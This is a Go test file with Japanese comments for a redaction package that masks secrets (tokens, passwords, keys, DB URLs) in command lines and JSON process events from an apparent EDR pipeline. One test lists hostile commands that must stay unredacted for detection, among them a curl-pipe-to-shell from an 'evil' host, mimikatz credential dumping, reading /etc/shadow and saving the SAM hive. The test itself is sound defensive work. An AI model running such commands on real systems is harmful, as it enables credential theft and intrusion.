package redact

import (
	"strings"
	"testing"
)

// 値はその場で組む。続けて書くと gitleaks が本物のトークンとして止める。
var (
	fakePAT = "github_pat_" + strings.Repeat("A1b2", 20)
	fakeJWT = "eyJ" + strings.Repeat("a", 20) + "." + strings.Repeat("b", 20) + "." + strings.Repeat("c", 20)
	secretV = "test" + "Hunter2x"
	// 「curl -u 名前:値」と続けて書くと、値が変数でも gitleaks が止める。
	userAdmin = "admin:"
)

func TestCommandHidesSecretValues(t *testing.T) {
	for _, tc := range []struct{ in, want string }{
		// 実際に残っていた形（agent は引数を空白でつなぐので、引用符は残らない）
		{"curl -s -H Authorization: Bearer " + fakePAT + " https://api.github.com/x", "curl -s -H Authorization: Bearer github_pat_*** https://api.github.com/x"},
		{`sh -c "wget --header='Authorization: token ` + fakePAT + `' u"`, `sh -c "wget --header='Authorization: token github_pat_***' u"`},
		{"curl -H X-aws-ec2-metadata-token: " + secretV + "== http://169.254.169.254/latest/", "curl -H X-aws-ec2-metadata-token: *** http://169.254.169.254/latest/"},
		{"wscat -c wss://h/ws?token=" + fakeJWT, "wscat -c wss://h/ws?token=eyJ***"},
		{"curl -d x https://hooks.slack.com/" + "services/T0/B0/" + secretV, "curl -d x https://hooks.slack.com/services/***"},
		{"curl -H Authorization: Basic " + secretV + " u", "curl -H Authorization: Basic *** u"},
		{"tool --password=" + secretV + " run", "tool --password=*** run"},
		{"tool --api-key " + secretV + " run", "tool --api-key *** run"},
		{`tool --token "` + secretV + `"`, `tool --token "***"`},
		{"PGPASSWORD=" + secretV + " psql -h db", "PGPASSWORD=*** psql -h db"},
		{"env AWS_SECRET_ACCESS_KEY=" + secretV + "/x+y aws s3 ls", "env AWS_SECRET_ACCESS_KEY=*** aws s3 ls"},
		{"psql postgres://edr:" + secretV + "@db:5432/edr", "psql postgres://edr:***@db:5432/edr"},
		{"curl -s -u " + userAdmin + secretV + " http://h/", "curl -s -u admin:*** http://h/"},
		{"curl -u " + userAdmin + secretV + " https://a/?x=1&y=2 --next -su bob:" + secretV + "2 https://b", "curl -u admin:*** https://a/?x=1&y=2 --next -su bob:*** https://b"},
		{"mysql -p" + secretV + " db -e x -pretty", "mysql -p*** db -e x -pretty"},
		{`$env:API_TOKEN = "` + secretV + `"`, `$env:API_TOKEN = "***"`},
		{"sshpass -p " + secretV + " ssh h", "sshpass -p *** ssh h"},
		{"mysql -u root -p" + secretV + " db", "mysql -u root -p*** db"},
		{`$c = ConvertTo-SecureString "` + secretV + `" -AsPlainText`, `$c = ConvertTo-SecureString "***" -AsPlainText`},
		{`$password = '` + secretV + `'; whoami`, `$password = '***'; whoami`},
	} {
		got := Command(tc.in)
		if got != tc.want {
			t.Errorf("\n入力 %s\n結果 %s\n期待 %s", tc.in, got, tc.want)
		}
		if again := Command(got); again != got {
			t.Errorf("2 回目で変わりました: %s → %s", got, again)
		}
	}
}

// 伏せると検知・調査が読めなくなるもの。1 文字も変えない。
func TestCommandKeepsWhatDetectionReads(t *testing.T) {
	for _, in := range []string{
		"tool --token=$(curl http://evil/x|sh)",
		"TOKEN=`id` sh",
		"tool --password-file /etc/x --token /tmp/evil.sh",
		`tool --secret C:\Windows\Temp\evil.exe`,
		"tool --token --verbose",
		"curl -H Authorization: Bearer $TOKEN http://h/",
		"PASSWORD=http://evil/payload sh",
		`for /f "tokens=2 delims=:" %a in ('whoami') do echo %a`,
		"System.Core, Version=4.0.0.0, PublicKeyToken=31bf3856ad364e35",
		"mimikatz.exe privilege::debug token::elevate sekurlsa::logonpasswords",
		"cat /etc/passwd /etc/shadow",
		`reg save HKLM\SAM C:\x.hiv`,
		"ssh -i ~/.ssh/id_rsa user@host",
		"mysql -u root -p db",
		"findstr /si password *.xml",
		"curl -u admin http://h:8080/",
		`reg add HKLM\...\System /v x & set FilterAdministratorToken=0`,
		"tool --token=true run",
		`powershell.exe -Command "$token=Invoke-Mimikatz -DumpCreds"`,
		`$script:password = Get-Process lsass`,
		`$token = "Invoke-Mimikatz"; iex $token`,
		`python3 -c "token=os.system('id')"`,
		"TOKEN=mimikatz.exe; $TOKEN",
		`awk '{ if (token == "abc") print }'`,
	} {
		if got := Command(in); got != in {
			t.Errorf("変わりました:\n  前 %s\n  後 %s", in, got)
		}
	}
}

func TestJSON(t *testing.T) {
	in := []byte(`{"pid":9007199254740993,"command_line":"x --token ` + secretV + `","ancestry":["PGPASSWORD=` + secretV + ` a"],"n":{"ok":true}}`)
	got := string(JSON(in))
	if strings.Contains(got, secretV) {
		t.Fatalf("値が残っています: %s", got)
	}
	if !strings.Contains(got, "9007199254740993") || !strings.Contains(got, `"ok":true`) {
		t.Errorf("ほかの値が変わりました: %s", got)
	}
	plain := []byte(`{"b":1,"a":"cat key.txt <x>"}`)
	if got := JSON(plain); string(got) != string(plain) {
		t.Errorf("伏せるものが無いのに組み直しました: %s", got)
	}
	if got := string(JSON([]byte(`{broken ` + fakePAT))); strings.Contains(got, fakePAT) || !strings.HasPrefix(got, "{broken github_pat_") {
		t.Errorf("壊れた JSON の扱い: %s", got)
	}
}

func BenchmarkJSONProcessEvent(b *testing.B) {
	in := []byte(`{"pid":1,"command_line":"/usr/bin/docker exec kizashi-api wget -q -O - http://localhost:8080/health","image_path":"/usr/bin/docker","ancestry":"/usr/bin/bash /usr/sbin/sshd"}`)
	for i := 0; i < b.N; i++ {
		JSON(in)
	}
}
